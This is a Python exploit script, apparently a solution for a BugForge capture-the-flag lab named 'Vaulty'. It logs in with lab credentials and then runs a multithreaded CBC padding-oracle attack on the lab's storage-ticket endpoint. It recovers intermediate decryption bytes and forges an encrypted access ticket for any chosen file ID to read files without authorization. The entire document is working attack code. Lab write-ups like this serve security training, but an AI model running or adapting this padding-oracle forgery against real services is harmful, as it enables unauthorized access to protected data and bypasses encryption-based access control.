# script by deepseek for bugforge room vaulty.
# youtube video walk through: https://youtu.be/tkxKUMlRBHg

import base64, os, sys, time, secrets, requests, urllib3
from concurrent.futures import ThreadPoolExecutor
urllib3.disable_warnings()

# Override with env vars after the lab is re-provisioned (the URL changes):
BASE=os.environ.get("VAULTLY_BASE","https://lab-1797142264301-vrmuzb.labs-app.bugforge.io")
EMAIL=os.environ.get("VAULTLY_EMAIL","owner@acme.test")
PASSWORD=os.environ.get("VAULTLY_PASSWORD","vaultly")
WORKERS=192; BATCH=128

_s=requests.Session()
_s.mount("https://",requests.adapters.HTTPAdapter(pool_connections=400,pool_maxsize=400,max_retries=0))
_pool=ThreadPoolExecutor(max_workers=WORKERS)
_DMEM={}  # in-memory only: tied to the CURRENT key, never read from disk

def login():
    r=_s.post(BASE+"/api/auth/login",
              data={"next":"/dashboard","email":EMAIL,"password":PASSWORD},
              allow_redirects=False,timeout=20)
    ok=any(c.name=="vaultly_session" for c in _s.cookies)
    print("login",r.status_code,"cookie_set",ok,flush=True)
    if not ok:
        print("  body:",r.text[:160],flush=True)
    return ok

def b64e(b): return base64.urlsafe_b64encode(bytes(b)).decode().rstrip("=")
def b64d(s):
    s=s.split("ticket=")[-1]
    return base64.urlsafe_b64decode(s+"="*(-len(s)%4))

def _get(tck):
    for _ in range(4):
        try:
            return _s.get(BASE+"/api/storage/objects?ticket="+tck,timeout=20,allow_redirects=False).status_code
        except Exception:
            time.sleep(0.05)
    return -1

def pad_valid(Y,X):
    s=_get(b64e(bytearray(48)+bytearray(Y)+bytearray(X)))
    if s in (400,401): return s==400
    s=_get(b64e(bytearray(48)+bytearray(Y)+bytearray(X)))
    return None if s not in (400,401) else s==400

def recover_D(X):
    X=bytes(X); key=X.hex()
    if key in _DMEM: return _DMEM[key]
    D=[0]*16
    for j in range(15,-1,-1):
        p=16-j; base=bytearray(16)
        for k in range(j+1,16): base[k]=D[k]^p
        found=None; g=0
        while g<256 and found is None:
            batch=list(range(g,min(g+BATCH,256)))
            def probe(gg):
                Y=bytearray(base); Y[j]=gg; return gg,pad_valid(Y,X)
            res=list(_pool.map(probe,batch))
            cands=[gg for gg,ok in res if ok is True]
            if cands:
                good=[]
                for gg in cands:
                    Y=bytearray(base); Y[j]=gg
                    if j>0:
                        Y[j-1]^=0xAA
                        if pad_valid(Y,X) is True: good.append(gg)
                    else:
                        Y[0]^=0xAA
                        if pad_valid(Y,X) is False: good.append(gg)
                found=good[0] if good else cands[0]
            g+=BATCH
        if found is None: raise RuntimeError(f"no pad j={j} {key}")
        D[j]=found^p
    _DMEM[key]=bytes(D); return bytes(D)

def pkcs7(b):
    n=16-len(b)%16; return bytes(b)+bytes([n])*n
def xor(a,b): return bytes(x^y for x,y in zip(a,b))

def get_ticket(fid):
    r=_s.get(BASE+f"/api/files/{fid}",allow_redirects=False,timeout=20)
    if r.status_code!=302 or "ticket=" not in r.headers.get("location",""):
        raise RuntimeError(f"cannot get ticket for {fid}: {r.status_code} {r.text[:120]}")
    return b64d(r.headers["location"])

def forge(fid, exp, jti=None):
    if jti is None: jti=secrets.token_hex(4)          # exactly 8 hex chars -- REQUIRED
    # Live C4/D4 from a fresh real ticket under the CURRENT key (no hardcoding).
    raw=get_ticket(1); C4=raw[64:80]
    print("live C4",C4.hex(),flush=True)
    D4b=recover_D(C4)
    print("live D4",D4b.hex(),flush=True)

    payload=('{"v":1,"jti":"%s","op":"get","file":%d,"exp":%d}'%(jti,fid,exp)).encode()
    pt=pkcs7(payload); assert len(pt)==64,(len(pt),payload)
    P1,P2,P3,P4=[pt[i:i+16] for i in range(0,64,16)]
    print("payload",payload,flush=True)
    t0=time.time()
    C3=xor(D4b,P4); D3=recover_D(C3); print("  C3 done t=",round(time.time()-t0,1),flush=True)
    C2=xor(D3,P3); D2=recover_D(C2); print("  C2 done t=",round(time.time()-t0,1),flush=True)
    C1=xor(D2,P2); D1=recover_D(C1); print("  C1 done t=",round(time.time()-t0,1),flush=True)
    IV=xor(D1,P1)
    assert xor(D1,IV)==P1 and xor(D2,C1)==P2 and xor(D3,C2)==P3 and xor(D4b,C3)==P4
    t=IV+C1+C2+C3+C4
    print("TICKET",t.hex(),flush=True)
    r=_s.get(BASE+"/api/storage/objects?ticket="+b64e(t),timeout=30,allow_redirects=False)
    print("STATUS",r.status_code,flush=True)
    print("BODY",r.content[:4000],flush=True)
    return r

if __name__=="__main__":
    if not login(): sys.exit("login failed (wrong URL/creds or lab down)")
    fid=int(sys.argv[1]); exp=int(sys.argv[2]) if len(sys.argv)>2 else int(time.time())+290
    jti=sys.argv[3] if len(sys.argv)>3 else None
    forge(fid,exp,jti)
